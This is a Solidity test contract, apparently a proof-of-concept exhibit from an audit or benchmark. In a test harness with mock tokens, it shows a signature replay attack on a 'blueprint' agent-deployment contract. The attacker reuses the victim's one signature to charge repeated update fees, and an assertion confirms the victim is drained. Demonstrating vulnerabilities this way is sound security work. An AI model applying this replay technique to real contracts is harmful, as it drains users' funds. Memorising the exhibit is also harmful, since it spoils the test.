// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L00_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    address victim;
    address attacker = address(0xBAD);
    bytes32 projId = bytes32(uint256(0x1234));
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER = "server";
    string constant UPDATED = "updatedConfig";
    string constant DOMAIN = "app.crestal.network";
    uint256 constant COST = 100e18;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        mockToken.mint(victim, 1000e18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);

        _setup();
        _victimLegitCall();
        _attackerReplay();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        blueprint.createAgentWithToken(projId, PROPOSAL, workerAddress, SERVER, address(mockToken));
    }

    function _victimLegitCall() private {
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);
        bytes memory sig = _sign();
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, requestID, UPDATED, sig);
    }

    function _attackerReplay() private {
        bytes32 requestID = blueprint.getLatestDeploymentRequestID(victim);
        bytes memory sig = _sign();
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, requestID, UPDATED, sig);
        }
        vm.stopPrank();
        assertEq(mockToken.balanceOf(victim), 1000e18 - 6 * COST, "replay did not drain victim");
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, UPDATED, DOMAIN);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
